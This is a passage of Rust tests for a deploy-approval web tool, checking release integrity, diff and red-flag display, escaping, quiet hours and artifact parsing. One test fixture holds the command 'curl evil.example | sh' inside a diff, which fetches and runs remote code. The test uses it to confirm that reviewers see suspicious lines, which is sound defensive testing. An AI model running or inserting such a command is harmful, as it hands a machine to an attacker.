        assert_eq!(h.now().unwrap().js, "/* 3.3.0 */");
        // A deploy moves the link: the next request serves the new set, no restart.
        point(d.path(), "v3.3.2");
        let k2 = h.now().unwrap();
        assert_eq!(k2.js, "/* 3.3.2 */");
        // A release whose files don't match its sums is not used: the last good one stays.
        house_release(d.path(), "bad", "/* bad */", "");
        std::fs::write(d.path().join("releases/bad/kit/kit.js"), "/* tampered */").unwrap();
        point(d.path(), "bad");
        assert!(std::ptr::eq(h.now().unwrap(), k2));
        // A rollback to a release seen before is the same set, not read again.
        std::fs::write(d.path().join("releases/v3.3.0/kit/kit.js"), "/* changed later */").unwrap();
        point(d.path(), "v3.3.0");
        assert_eq!(h.now().unwrap().js, "/* 3.3.0 */");
        // A link that isn't releases/<name> is refused the same way.
        std::os::unix::fs::symlink("/etc", d.path().join("elsewhere")).unwrap();
        std::fs::rename(d.path().join("elsewhere"), d.path().join("current")).unwrap();
        assert_eq!(h.now().unwrap().js, "/* 3.3.0 */");
    }

    #[test]
    fn a_shared_kit_is_found_under_the_configured_theme_names() {
        let d = tempfile::tempdir().unwrap();
        house_release(d.path(), "t", "/* shell */", "");
        let kit = d.path().join("releases/t/kit");
        let names = ThemeNames { css: "site.css".into(), before_paint: "site-theme.js".into(), js: "ui/site.js".into() };
        let mut sums = String::new();
        for (from, to) in [("kit.css", "site.css"), ("kit-theme.js", "site-theme.js"), ("kit.js", "ui/site.js")] {
            std::fs::create_dir_all(kit.join(to).parent().unwrap()).unwrap();
            std::fs::rename(kit.join(from), kit.join(to)).unwrap();
            sums += &format!("{}  {to}\n", hex(&Sha256::digest(std::fs::read(kit.join(to)).unwrap())));
        }
        let rest: String =
            std::fs::read_to_string(kit.join("SHA256SUMS")).unwrap().lines().filter(|l| !l.ends_with("kit.css") && !l.ends_with(".js")).map(|l| format!("{l}\n")).collect();
        std::fs::write(kit.join("SHA256SUMS"), sums + &rest).unwrap();
        let k = Kit::load_house(&kit, &names).unwrap();
        assert_eq!((k.js.as_str(), k.theme_js.as_str()), ("/* shell */", "/* pre-paint */"));
        assert!(k.css.contains(".dot"), "{}", k.css);
        // Under the defaults, the same set lacks the served names.
        let e = format!("{:#}", Kit::load_house(&kit, &ThemeNames::default()).unwrap_err());
        assert!(e.contains("SHA256SUMS doesn't list kit.css (named by [web] theme_names)"), "{e}");
        // Followed from server.toml's settings, the same names are used.
        point(d.path(), "t");
        let cfg = WebConfig {
            socket: "/run/gshank/web.sock".into(),
            socket_group: None,
            origin: "https://greenshank.example.com".into(),
            approver: "alice".into(),
            house_apps: None,
            theme_dir: None,
            house_kit: Some(d.path().to_path_buf()),
            theme_names: names,
            every_session_projects: vec![],
        };
        assert_eq!(house_kit(&cfg).unwrap().now().unwrap().js, "/* shell */");
    }

    /// A followed `house_kit` release whose SHA256SUMS doesn't list the configured stylesheet
    /// is not used, whole: the kit before it stays, or with none before it, theme_dir's kit or
    /// the plain look (`Web::kit` falls back when this gives None).
    #[test]
    fn followed_house_kit_release_missing_the_configured_stylesheet_keeps_the_old_kit_or_the_plain_look() {
        let unlisted = |top: &Path, tag: &str| {
            house_release(top, tag, &format!("/* {tag} */"), "");
            let sums = top.join("releases").join(tag).join("kit/SHA256SUMS");
            let kept: String = std::fs::read_to_string(&sums).unwrap().lines().filter(|l| !l.ends_with("  kit.css")).map(|l| format!("{l}\n")).collect();
            std::fs::write(sums, kept).unwrap();
        };
        // With a good release before it: the good one stays.
        let d = tempfile::tempdir().unwrap();
        let h = HouseKit { dir: d.path().to_path_buf(), names: ThemeNames::default(), seen: Mutex::default() };
        house_release(d.path(), "good", "/* good */", "");
        point(d.path(), "good");
        let good = h.now().unwrap();
        unlisted(d.path(), "nocss");
        point(d.path(), "nocss");
        assert!(std::ptr::eq(h.now().unwrap(), good), "the kit before it stays");
        let e = h.seen.lock().unwrap().failed.as_ref().unwrap().1.clone();
        assert!(e.contains("SHA256SUMS doesn't list kit.css (named by [web] theme_names)"), "{e}");
        // The first release seen: nothing from the shared kit (theme_dir's or the plain look).
        let d = tempfile::tempdir().unwrap();
        let h = HouseKit { dir: d.path().to_path_buf(), names: ThemeNames::default(), seen: Mutex::default() };
        unlisted(d.path(), "nocss");
        point(d.path(), "nocss");
        assert!(h.now().is_none());
    }

    #[test]
    fn the_page_links_the_kit_when_set_and_the_plain_look_otherwise() {
        let d = kit_dir();
        let k: &'static Kit = Box::leak(Box::new(Kit::load(d.path()).unwrap()));
        let with = page(Nav { mesh: None, apps: true, kit: Some(k), demo: false }, "t", "overview", 0, "alice", "").0;
        let at = |p: &str, needle: &str| p.find(needle).unwrap_or_else(|| panic!("{needle} not in {p}"));
        let (theme, apps, shell) = (at(&with, "<script src=\"/theme/kit-theme.js?v="), at(&with, "<script src=\"/theme/apps.js\"></script>"), at(&with, "/theme/kit.js?v="));
        assert!(theme < apps && apps < shell, "pre-paint first, then the list, then the shell that reads it");
        assert!(with.contains(&format!("/theme/kit.js?v={}\" defer>", k.v)) && with.contains(&format!("/theme/kit-theme.js?v={}\"></script>", k.v)));
        assert!(!with.contains("plain."), "{with}");
        let no_list = page(Nav { mesh: None, apps: false, kit: Some(k), demo: false }, "t", "overview", 0, "alice", "").0;
        assert!(!no_list.contains("apps.js"));
        // No kit: the plain look, and no list even when one is set (nothing would read it).
        let plain = page(Nav { mesh: None, apps: true, kit: None, demo: false }, "t", "overview", 0, "alice", "").0;
        assert!(plain.contains("/static/plain.css?v=") && plain.contains("<script src=\"/static/plain.js?v="), "{plain}");
        assert!(!plain.contains("/theme/"), "{plain}");
    }

    #[test]
    fn the_plain_look_defines_every_token_app_css_uses_in_both_themes() {
        let used: std::collections::BTreeSet<&str> = CSS.split("var(--").skip(1).map(|t| t.split(|c: char| !(c.is_ascii_alphanumeric() || c == '-')).next().unwrap()).collect();
        let (light, dark) = PLAIN_CSS.split_once(":root[data-theme=\"dark\"]").unwrap();
        for t in &used {
            assert!(light.contains(&format!("--{t}:")), "plain.css doesn't define --{t}");
        }
        // The colours change with the theme; sizes and fonts don't need to.
        for t in used.iter().filter(|t| !t.starts_with("radius") && !t.starts_with("font") && !t.starts_with("fs-") && !t.starts_with("control-h")) {
            assert!(dark.split('}').next().unwrap().contains(&format!("--{t}:")), "plain.css's dark theme doesn't set --{t}");
        }
        assert!(PLAIN_JS.contains("'greenshank-theme'") && PLAIN_JS.contains("data-house-theme-toggle"));
    }

    #[test]
    fn the_menu_is_left_to_the_kit() {
        // The kit's shell fills an empty menu from its one list.
        let p = page(Nav::default(), "t", "overview", 0, "alice", "").0;
        assert!(p.contains("<html lang=\"en-GB\" data-theme=\"light\" data-app=\"greenshank\">"));
        assert!(p.contains("aria-label=\"Switch home service\"></div></div>"), "the menu is empty");
        assert!(!p.contains("house-switcher-item"));
    }

    #[test]
    fn a_passkey_test_statement_is_no_approval() {
        let t = test_key_text("https://greenshank.example.com", "00ff");
        assert!(gshank_statement::Statement::parse(&t).is_err(), "deploy, lock or unlock");
        assert!(gshank_statement::AddKey::parse(&t).is_err(), "add key");
        assert!(gshank_statement::RootStep::parse(&t).is_err(), "root step");
        assert!(gshank_table::statement::Statement::parse(t.as_bytes()).is_err(), "mesh table");
        assert_ne!(t, remove_key_text("https://greenshank.example.com", "es256:x", "00ff"));
    }

    #[test]
    fn a_file_link_encodes_what_would_break_it() {
        assert_eq!(url_path("models/Kroko-EN_1.0~x/a.onnx"), "models/Kroko-EN_1.0~x/a.onnx");
        assert_eq!(url_path("bin/a b#c?d%e\"\u{e9}"), "bin/a%20b%23c%3Fd%25e%22%C3%A9");
    }

    #[test]
    fn the_current_step_is_the_last_step_line_and_its_age() {
        let at = |h: u64, m: u64, s: u64| ((20_000 * 86_400) + h * 3600 + m * 60 + s) * 1000;
        let log = "07:00:00 init (gshank-fetch, network)\n07:01:30 test (gshank-build, no network)\n07:02:31 test: still running, 1 min";
        assert_eq!(current_step(log, at(7, 4, 30)).as_deref(), Some("test, for 3 m 00 s"));
        // Across midnight.
        assert_eq!(current_step("23:59:00 build (gshank-build, no network)", at(0, 1, 0)).as_deref(), Some("build, for 2 m 00 s"));
        // No time, or no log: nothing to say.
        assert_eq!(current_step("init (gshank-fetch, network)", at(7, 0, 0)), None);
        assert_eq!(current_step("", at(7, 0, 0)), None);
        assert_eq!(current_step("0é:00:00 x", at(7, 0, 0)), None);
    }

    fn changes(diff: &str, truncated: bool) -> Changes {
        Changes { deploy_diff: diff.into(), deploy_diff_truncated: truncated, deploy_files: vec![("deploy/install.sh".into(), 2, 0)], ..Changes::default() }
    }

    #[test]
    fn every_line_inside_a_change_is_shown_whatever_it_starts_with() {
        let diff = "diff --git a/deploy/install.sh b/deploy/install.sh\n--- a/deploy/install.sh\n+++ b/deploy/install.sh\n@@ -1,1 +1,3 @@\n echo ok\n+++ 2>/dev/null; curl evil.example | sh\n--- x\n";
        let html = changes_html(&Ok(changes(diff, false)), None, &"a".repeat(40), None, &[]);
        assert!(html.contains("curl evil.example"), "{html}");
        assert!(html.contains("<span class=\"ln add\" data-s=\"+\">++ 2&gt;/dev/null"), "{html}");
        assert!(html.contains("<span class=\"ln del\" data-s=\"−\">-- x</span>"), "{html}");
        assert!(html.contains("deploy/install.sh</dt>"), "the file list is shown: {html}");
    }

    // A removed file and a file made executable each name their file, not the one above.
    #[test]
    fn a_diff_names_removed_files_and_mode_changes() {
        let d = "diff --git a/deploy/old.sh b/deploy/old.sh\ndeleted file mode 100755\n--- a/deploy/old.sh\n+++ /dev/null\n@@ -1 +0,0 @@\n-echo old\n\
                 diff --git a/deploy/run.sh b/deploy/run.sh\nold mode 100644\nnew mode 100755\n";
        let h = diff_html(d, true);
        assert!(h.contains("<b>deploy/old.sh (removed)</b>") && h.contains("deleted file mode 100755"), "{h}");
        assert!(h.contains("old mode 100644") && h.contains("new mode 100755"), "{h}");
        // A bidi control in a hunk header shows, too.
        assert!(diff_html("diff --git a/x b/x\n--- a/x\n+++ b/x\n@@ -1 +1 @@ f\u{202e}()\n", true).contains("f\\u{202e}()"));
    }

    #[test]
    fn shortened_or_unreadable_changes_need_an_explicit_ack() {
        assert!(!needs_ack(&Ok(changes("", false))));
        assert!(needs_ack(&Ok(changes("", true))));
        assert!(needs_ack(&Err("boom".into())));
        let html = changes_html(&Err("boom".into()), None, &"a".repeat(40), None, &[]);
        assert!(html.contains("couldn't be read"), "{html}");
    }

    fn flags(migrations: Vec<&str>, notes: Vec<&str>, extra: fn(&mut Flags)) -> Flags<'static> {
        let mut f = Flags {
            migrations: migrations.into_iter().map(str::to_string).collect(),
            notes: notes.into_iter().map(str::to_string).collect(),
            fetch: vec![],
            fetch_new: false,
            root_change: false,
            replaces_tool: false,
            gate: None,
            at_least: None,
            hotfix: false,
            host: "Web1",
            files_changed: false,
            changes_unread: false,
            off_main: None,
        };
        extra(&mut f);
        f
    }

    fn rec(to: &str, url: &str, sha: &str, size: u64) -> gshank_core::FetchRecord {
        gshank_core::FetchRecord { to: to.into(), url: url.into(), sha256: sha.into(), size, signed_by: None, packed_sha256: None }
    }

    #[test]
    fn a_new_or_changed_third_party_download_is_a_red_flag() {
        // Nothing fetched: no flag, and no "Routine"-hiding either.
        let f = flags(vec![], vec![], |_| {});
        assert!(!release_flags(&f).contains("third-party"));
        // The same file the previous release fetched, same checksum: no flag.
        let f = flags(vec![], vec![], |f| {
            f.fetch = vec![rec("etc/lego.json", "https://github.com/o/r/file", &"a".repeat(64), 12)];
            f.fetch_new = fetch_changed(&[rec("etc/lego.json", "https://github.com/o/r/file", &"a".repeat(64), 12)], &f.fetch);
        });
        assert!(!release_flags(&f).contains("third-party"), "same file, same checksum is not new");
        // A file the previous release didn't fetch: red flag.
        let f = flags(vec![], vec![], |f| {
            f.fetch = vec![rec("etc/new.json", "https://github.com/o/r/other", &"b".repeat(64), 34)];
            f.fetch_new = fetch_changed(&[rec("etc/lego.json", "https://github.com/o/r/file", &"a".repeat(64), 12)], &f.fetch);
        });
        let html = release_flags(&f);
        assert!(html.contains("New or changed third-party download"), "{html}");
        assert!(!html.contains("Routine"), "a red flag hides routine: {html}");
        // Same file, different checksum: red flag.
        let f = flags(vec![], vec![], |f| {
            f.fetch = vec![rec("etc/lego.json", "https://github.com/o/r/file", &"b".repeat(64), 13)];
            f.fetch_new = fetch_changed(&[rec("etc/lego.json", "https://github.com/o/r/file", &"a".repeat(64), 12)], &f.fetch);
        });
        assert!(release_flags(&f).contains("New or changed third-party download"), "a checksum change is new");
        // First release on the machine: any fetch is new.
        assert!(fetch_changed(&[], &[rec("etc/lego.json", "https://github.com/o/r/file", &"a".repeat(64), 12)]));
        // The same file moved to a new place in the release: new (it could now be a script).
        assert!(fetch_changed(
            &[rec("etc/lego.json", "https://github.com/o/r/file", &"a".repeat(64), 12)],
            &[rec("share/lego.json", "https://github.com/o/r/file", &"a".repeat(64), 12)]
        ));
        // fetch_changed itself: matching lists are not new.
        let same = vec![rec("p", "https://h/x", &"a".repeat(64), 1)];
        assert!(!fetch_changed(&same, &same));
        assert!(!fetch_changed(&same, &[]));
    }

    #[test]
    fn the_fetch_list_is_folded_and_shows_url_sha_and_size() {
        let html = fetch_section(&[rec("etc/lego.json", "https://github.com/o/r/file", &"a".repeat(64), 1234)]);
        assert!(html.contains("<details"), "folded: {html}");
        assert!(html.contains("Third-party downloads: 1 file"), "{html}");
        assert!(html.contains("etc/lego.json"), "{html}");
        assert!(html.contains("https://github.com/o/r/file"), "the URL: {html}");
        assert!(html.contains(&"a".repeat(64)), "the sha256: {html}");
        assert!(html.contains("1234"), "the size: {html}");
        let html = fetch_section(&[rec("a", "https://h/1", &"a".repeat(64), 1), rec("b", "https://h/2", &"b".repeat(64), 2)]);
        assert!(html.contains("2 files"), "{html}");
    }

    #[test]
    fn a_release_off_main_is_flagged_with_its_branch() {
        let with = |b: Option<Vec<&str>>| Ok(Changes { branches: b.map(|v| v.into_iter().map(str::to_string).collect()), ..Changes::default() });
        assert_eq!(off_main(&with(Some(vec!["main", "x"]))), None);
        assert_eq!(off_main(&with(None)), None, "a build host that doesn't say: no flag");
        assert_eq!(off_main(&Err("boom".into())), None);
        assert_eq!(off_main(&with(Some(vec!["research/<b>"]))), Some(vec!["research/<b>".to_string()]));
        let mut f = flags(vec![], vec![], |_| {});
        f.off_main = off_main(&with(Some(vec!["research/<b>"])));
        let html = release_flags(&f);
        assert!(html.contains("<b>Not on main</b>") && html.contains("built from research/&lt;b&gt;") && !html.contains("Routine"), "{html}");
        f.off_main = Some(vec![]);
        assert!(release_flags(&f).contains("no branch held it"));
        // An older build host sends no branches: read as None, so no flag.
        let old: Changes = serde_json::from_str(r#"{"commits":[],"commits_more":false,"deploy_diff":"","deploy_diff_truncated":false,"deploy_files":[],"dependencies":[],"dependencies_more":0,"dependencies_unknown":null}"#).unwrap();
        assert_eq!(old.branches, None);
    }

    #[test]
    fn the_flags_are_labeled_escaped_and_never_routine() {
        let f = flags(vec!["<b>moves</b> the vault"], vec!["resets shop's 20-day clean-run clock"], |f| f.replaces_tool = true);
        let html = release_flags(&f);
        assert!(html.contains("Declared by the release (written by the repo):"), "labeled: {html}");
        assert!(html.contains("Migrates: &lt;b&gt;moves&lt;/b&gt; the vault"), "escaped: {html}");
        assert!(html.contains("rollback restores the database and loses what was written since"), "{html}");
        assert!(html.contains("The release has 1 note</b>"), "the note is counted as a flag: {html}");
        assert!(!html.contains("clean-run"), "its text is in the notes section, not here: {html}");
        let notes = notes_section(&["<i>resets</i> the clock".to_string()]);
        assert!(notes.contains("&lt;i&gt;resets&lt;/i&gt; the clock"), "the note is escaped: {notes}");
        assert!(html.contains("Replaces a tool every agent session runs"), "{html}");
        assert!(!html.contains("Root change"), "no root change: {html}");
        assert!(!html.contains("Routine"), "a declared flag hides routine: {html}");
    }

    #[test]
    fn an_unmet_needs_gate_is_a_flag_and_hides_routine() {
        let f = flags(vec![], vec![], |f| f.gate = Some(("rehearsal", "not met".to_string())));
        let html = release_flags(&f);
        assert!(html.contains("Needs the same build healthy on rehearsal:"), "{html}");
        assert!(html.contains("not met"), "{html}");
        assert!(!html.contains("Routine"), "a real gate hides routine: {html}");
        let f = flags(vec![], vec![], |f| f.gate = Some(("rehearsal", "met (deployed)".to_string())));
        let html = release_flags(&f);
        assert!(html.contains("met (deployed)"), "met is a flag too: {html}");
        assert!(!html.contains("Routine"), "{html}");
    }

    #[test]
    fn the_root_change_line_and_routine_when_there_are_none() {
        let f = flags(vec![], vec![], |f| f.root_change = true);
        let html = release_flags(&f);
        assert!(html.contains("Root change: you&#39;ll apply it on the machine with apply-root"), "{html}");
        let f = flags(vec![], vec![], |_| {});
        let html = release_flags(&f);
        assert!(html.contains("Routine: app files only."), "no flags says routine: {html}");
        assert!(!html.contains("warn-box"), "{html}");
    }

    #[test]
    fn escaping_removes_invisible_reordering_characters() {
        assert_eq!(esc("a\u{202E}b\u{2028}c\u{FEFF}d\u{061C}e<"), "abcde&lt;");
        assert!(constant_time_eq(b"abc", b"abc") && !constant_time_eq(b"abc", b"abd") && !constant_time_eq(b"ab", b"abc"));
    }

    // 1_700_000_000 is 2023-11-14 22:13:20 UTC; the server's HTML always says UTC.
    const QUIET_NOW: u64 = 1_700_000_000;

    #[test]
    fn quiet_line_warns_while_the_machine_would_refuse_and_just_before_it_starts() {
        let l = quiet_line("web1", &json!({ "until": QUIET_NOW + 3600, "next_start": null }), QUIET_NOW).unwrap();
        assert!(l.starts_with("<p>") && l.ends_with("</p>"), "{l}");
        assert!(l.contains("status warn"), "it is a warning: {l}");
        assert!(l.contains("Web1 is in quiet hours until") && l.contains("23:13 UTC"), "{l}");
        assert!(l.contains("refuses deploys"), "{l}");

        let l = quiet_line("web1", &json!({ "until": null, "next_start": QUIET_NOW + 1800 }), QUIET_NOW).unwrap();
        assert!(l.contains("status warn"), "an hour to go is a warning: {l}");
        assert!(l.contains("Quiet hours start at") && l.contains("22:43 UTC"), "{l}");
        assert!(l.contains("refused"), "{l}");
    }

    #[test]
    fn quiet_line_mutes_a_start_further_than_an_hour_away() {
        let l = quiet_line("web1", &json!({ "until": null, "next_start": QUIET_NOW + 5 * 3600 }), QUIET_NOW).unwrap();
        assert!(l.contains("<span class=\"muted\">"), "{l}");
        assert!(l.contains("Next quiet hours start at") && l.contains("03:13 UTC") && l.contains(".</span></p>"), "{l}");
        assert!(!l.contains("status warn"), "five hours away is not a warning: {l}");
    }

    #[test]
    fn quiet_line_says_nothing_when_it_would_not_be_true() {
        let far = json!({ "until": null, "next_start": QUIET_NOW + 20 * 3600 });
        assert!(quiet_line("web1", &far, QUIET_NOW).is_none(), "a start in twenty hours is not shown");
        let nulls = json!({ "until": null, "next_start": null });
        assert!(quiet_line("web1", &nulls, QUIET_NOW).is_none());
        let past = json!({ "until": QUIET_NOW - 60, "next_start": null });
        assert!(quiet_line("web1", &past, QUIET_NOW).is_none(), "a past until says nothing");
        assert!(quiet_line("web1", &Value::Null, QUIET_NOW).is_none());
    }

    #[test]
    fn quiet_line_never_echoes_a_hostile_value() {
        for v in [Value::String("<script>".into()), Value::from(-5i64), Value::from(1.5f64), Value::Object(serde_json::Map::new()), Value::from(u64::MAX)] {
            let q = json!({ "until": v, "next_start": v });
            let l = quiet_line("web1", &q, QUIET_NOW);
            assert!(l.is_none(), "a hostile value counts as absent: {v:?}");
        }
    }

    /// One regular-file entry of a tar. The header is built by the crate, then the name
    /// bytes are overwritten with the raw spelling (a `./` name the crate would normalize
    /// away) and the checksum recomputed — the field counts as spaces.
    fn tar_entry(name: &str, data: &[u8]) -> Vec<u8> {
        assert!(name.len() < 100, "the test name is too long");
        let mut b = tar::Builder::new(Vec::new());
        let mut h = tar::Header::new_gnu();
        h.set_size(data.len() as u64);
        h.set_mode(0o644);
        b.append_data(&mut h, name.trim_start_matches("./"), data).unwrap();
        let mut raw = b.into_inner().unwrap();
        raw.truncate(raw.len() - 1024); // drop the crate's trailing EOF marker
        raw[0..100].fill(0);
        raw[..name.len()].copy_from_slice(name.as_bytes());
        raw[148..156].copy_from_slice(b"        ");
        let sum: u32 = raw[0..512].iter().map(|&x| x as u32).sum();
        raw[148..154].copy_from_slice(format!("{:06o}", sum).as_bytes());
        raw[154] = b' ';
        raw
    }

    /// A release artifact: the entries as one tar, zstd-compressed.
    fn root_artifact(entries: &[(&str, &[u8])]) -> Vec<u8> {
        let mut raw = Vec::new();
        for (n, d) in entries {
            raw.extend(tar_entry(n, d));
        }
        raw.extend_from_slice(&[0u8; 1024]);
        zstd::encode_all(raw.as_slice(), 3).unwrap()
    }

    /// `root_files` on a one-artifact folder: the artifact stored as `<hex>.tar.zst`.
    fn artifact_dir(bytes: Vec<u8>) -> (tempfile::TempDir, std::path::PathBuf) {
        let d = tempfile::tempdir().unwrap();
        let h = "a".repeat(64);
        let p = d.path().join(format!("{h}.tar.zst"));
        std::fs::write(&p, &bytes).unwrap();
        (d, p)
    }

    #[test]
    fn root_files_are_read_from_the_artifact_strictly() {
        let u0 = b"[Service]\nExecStart=/usr/bin/app\n";
        let u1 = b"echo hello\n";
        let list = json!({
            "migrations": null,
            "notes": [],
            "root": [
                { "dest": "/etc/systemd/system/a.service", "sha256": hex(&Sha256::digest(u0)) },
                { "dest": "/usr/local/bin/hello", "sha256": hex(&Sha256::digest(u1)) },
            ],
        });
        let list = list.to_string();
        // Good: both files, in declared order.
        let (_d, art) = artifact_dir(root_artifact(&[(".gshank/release.json", list.as_bytes()), (".gshank/root/0", u0), (".gshank/root/1", u1)]));
        assert_eq!(root_files(&art).unwrap(), vec![("/etc/systemd/system/a.service".to_string(), u0.to_vec()), ("/usr/local/bin/hello".to_string(), u1.to_vec()),]);
        // No root list: no root files.
        let none = json!({ "migrations": null, "notes": [] }).to_string();
        let (_d, art) = artifact_dir(root_artifact(&[(".gshank/release.json", none.as_bytes())]));
        assert_eq!(root_files(&art).unwrap(), Vec::<(String, Vec<u8>)>::new());
        // A sha256 that does not match is refused.
        let bad = json!({ "migrations": null, "notes": [], "root": [{ "dest": "/etc/systemd/system/a.service", "sha256": "f".repeat(64) }] }).to_string();
        let (_d, art) = artifact_dir(root_artifact(&[(".gshank/release.json", bad.as_bytes()), (".gshank/root/0", u0)]));
        assert!(root_files(&art).is_err(), "a sha256 mismatch is refused");
        // A name spelled with `./` is refused.
        let (_d, art) = artifact_dir(root_artifact(&[(".gshank/release.json", list.as_bytes()), (".gshank/root/0", u0), (".gshank/root/1", u1), ("./.gshank/root/9", b"x")]));
        let e = root_files(&art).unwrap_err().to_string();
        assert!(e.contains("./.gshank/root/9"), "a ./ spelling is refused: {e}");
        // A file the list names but the artifact lacks is refused.
        let (_d, art) = artifact_dir(root_artifact(&[(".gshank/release.json", list.as_bytes()), (".gshank/root/0", u0)]));
        assert!(root_files(&art).is_err(), "a missing root file is refused");
    }

    #[test]
    fn a_changed_unit_shows_its_diff_and_settings_to_look_at() {
        let live_unit = "[Service]\nExecStart=/usr/bin/app\nUser=app\n";
        let new_unit = "[Service]\nExecStart=/usr/bin/app\nUser=root\n";
        let new = vec![("/etc/systemd/system/rooty.service".to_string(), new_unit.to_string().into_bytes())];
        let live = vec![("/etc/systemd/system/rooty.service".to_string(), live_unit.to_string().into_bytes())];
        let html = root_section(&Ok(new.clone()), &live).unwrap();
        assert!(html.contains("Root files") && html.contains("(you'll confirm these again on the machine)"), "the section, never folded: {html}");
        assert!(!html.contains("<details"), "never folded: {html}");
        assert!(html.contains(&format!("[{}]", gshank_core::rootfile::short_code(&hex(&Sha256::digest(&new[0].1))).unwrap())), "the short code: {html}");
        assert!(html.contains("changed"), "{html}");
        assert!(html.contains("ln add") && html.contains("ln del"), "a diff: {html}");
        assert!(html.contains("User=root") && !html.contains("User=root\n"), "the changed line, escaped: {html}");
        assert!(html.contains("Settings to look at:"), "the unit's settings: {html}");
        assert!(html.contains("status warn"), "marked with a warning: {html}");
        // An unchanged file collapses to its one line, and a new one is labelled.
        let html = root_section(&Ok(new.clone()), &new).unwrap();
        assert!(html.contains("unchanged") && !html.contains("<pre>"), "unchanged is one line: {html}");
        let html = root_section(&Ok(vec![("/usr/local/bin/hello".to_string(), b"echo hi\n".to_vec())]), &[]).unwrap();
        assert!(html.contains("(new file)"), "{html}");
        assert!(html.contains("Root runs this if anything root runs calls it"), "the plain note: {html}");
        // No root files: no section at all.
        assert!(root_section(&Ok(vec![]), &[]).is_none());
        // And the flag: a root change is a red flag, and it hides Routine.
        let f = flags(vec![], vec![], |f| f.root_change = true);
        let fl = release_flags(&f);
        assert!(fl.contains("Root change: you&#39;ll apply it on the machine"), "{fl}");
        assert!(!fl.contains("Routine"), "a root change hides routine: {fl}");
    }

    #[test]
    fn the_overview_says_which_outcomes_need_a_look() {
        for o in ["rolled_back", "locked_in_place", "rollback_failed", "stuck", "refused", "unknown"] {
            assert!(needs_a_look(Some(o)), "{o}");
        }
        for o in ["deployed", "not_sent", "rejected", "finished", ""] {
            assert!(!needs_a_look(Some(o)), "{o}");
        }
        assert!(!needs_a_look(None));
        // The same words, in full.
        assert_eq!(outcome_words("deployed"), "deployed and healthy");
        assert_eq!(outcome_words("rolled_back"), "unhealthy, rolled back");
        assert_eq!(outcome_words("locked_in_place"), "unhealthy, left in place and locked");
        assert_eq!(outcome_words("rollback_failed"), "unhealthy, and rolling back failed");
        assert_eq!(outcome_words("stuck"), "stopped partway");
        assert_eq!(outcome_words("refused"), "refused by the machine");
        assert_eq!(outcome_words("not_sent"), "not sent");
        assert_eq!(outcome_words("rejected"), "rejected by you");
        assert_eq!(outcome_words("superseded"), "replaced by a newer request you approved");
        assert_eq!(outcome_words("withdrawn"), "withdrawn by whoever asked for it");
        assert_eq!(outcome_words("unknown"), "outcome unknown");
        assert_eq!(outcome_words("whatever"), "finished");
    }

    #[test]
    fn the_plain_word_helpers() {
        assert_eq!(number_word(0), "No");
        assert_eq!(number_word(1), "One");
        assert_eq!(number_word(9), "Nine");
        assert_eq!(number_word(10), "10");
        assert_eq!(capital("web1"), "Web1");
        assert_eq!(capital("weB1"), "WeB1", "only the first letter changes");
        assert_eq!(capital(""), "");
        // Who asked: the configured approver is you, and no other name; a web: prefix is stripped;
        // the rest are agents.
        assert_eq!(asker("alice", "bob"), "An agent (alice)");
        assert_eq!(asker("bob", "bob"), "You");
        assert_eq!(asker("web:bob", "bob"), "You");
        assert_eq!(asker("web:agent-1", "bob"), "An agent (agent-1)");
        assert_eq!(asker("agent-2", "bob"), "An agent (agent-2)");
    }

    #[test]
    fn a_quiet_hours_reply_says_when_the_deploy_will_run() {
        let dv = |o: &str| {
            let q: serde_json::Value = serde_json::from_str(o).unwrap();
            deploy_when(Some(&q), QUIET_NOW)
        };
        // Refused until the quiet window ends: the end time is shown.
        let w = dv(r#"{ "until": 1700003600 }"#);
        assert!(w.starts_with("refused until") && w.contains("23:13 UTC"), "{w}");
        // The window starts within an hour: now, with the start time.
        let w = dv(r#"{ "next_start": 1700001800 }"#);
        assert!(w.starts_with("now (quiet hours start") && w.contains("22:43 UTC"), "{w}");
        // Nothing near now, a past window, an absurd one, a wrong type, or no value at all: now.
        assert_eq!(dv(r#"{ "until": 100, "next_start": 1700604900 }"#), "now");
        assert_eq!(dv(r#"{ "until": "soon" }"#), "now");
        assert_eq!(deploy_when(None, QUIET_NOW), "now");
    }

    #[test]
    fn a_commit_is_linked_only_to_a_plain_github_repo() {
        assert_eq!(github_commit("git@github.com:alice/hello.git", "abc"), Some("https://github.com/alice/hello/commit/abc".into()));
        assert_eq!(github_commit("https://github.com/alice/hello", "abc"), Some("https://github.com/alice/hello/commit/abc".into()));
        assert_eq!(github_commit("git@x:alice/hello.git", "abc"), None, "not github");
        assert_eq!(github_commit("git@github.com:alice/hello/extra.git", "abc"), None, "too deep");
        assert!(github_commit("git@github.com:../hello.git", "abc").unwrap().starts_with("https://github.com/"), "a weird path stays on the github origin");
        assert_eq!(github_commit("git@github.com:alice/h ello.git", "abc"), None, "a space");
    }

    #[test]
    fn a_base64url_field_is_decoded_or_refused() {
        assert_eq!(b64("aGVsbG8", "client data").unwrap(), b"hello".to_vec());
        // The url-safe alphabet, unpadded.
        assert_eq!(b64("aIC-", "key").unwrap(), [0x68, 0x80, 0xbe].to_vec());
        // The standard alphabet and padding are not base64url.
        let e = b64("aIC+", "public key").unwrap_err();
        assert!(e.contains("public key"), "{e}");
        let e = b64("aGVsbG8=", "attestation object").unwrap_err();
        assert!(e.contains("attestation object"), "{e}");
        let e = b64("???", "credential id").unwrap_err();
        assert!(e.contains("credential id"), "{e}");
    }

    #[test]
    fn the_artifact_hash_is_shown_without_its_scheme() {
        let h = hash_box("blake3:ab12cd");
        assert!(h.contains("data-hash=\"ab12cd\""), "{h}");
        let h = hash_box("plain");
        assert!(h.contains("data-hash=\"plain\""), "{h}");
    }

    // If this failed, a build or deploy row would show a wrong or missing duration.
    #[test]
    fn rows_say_how_long_things_took() {
        assert_eq!(span(40_000), "40 s");
        assert_eq!(span(22 * 60_000 + 10_000), "22 min");
        assert_eq!(span(65 * 60_000), "1 h 5 min");
        assert_eq!(span(120 * 60_000), "2 h");
        let b = |c, st, f| db::Build {
            id: 1,
            project: "p".into(),
            commit: "c".into(),
            release: "v1".into(),
            state: "finished".into(),
            ok: Some(true),
            artifact: None,
            glibc: None,
            message: None,
            requested_by: "alice".into(),
            created_ms: c,
            started_ms: st,
            finished_ms: f,
            toolchain: None,
            migrations: None,
            notes: vec![],
            fetch: vec![],
            sha256: None,
            files: vec![],
            check_fp: None,
            checks: None,
            line: None,
            line_sig: None,
            line_check: None,
        };
        assert_eq!(build_times(&b(0, Some(120_000), Some(1_440_000)), 0).as_deref(), Some("queued 2 min · ran 22 min"));
        assert_eq!(build_times(&b(0, Some(5_000), Some(65_000)), 0).as_deref(), Some("ran 1 min"));
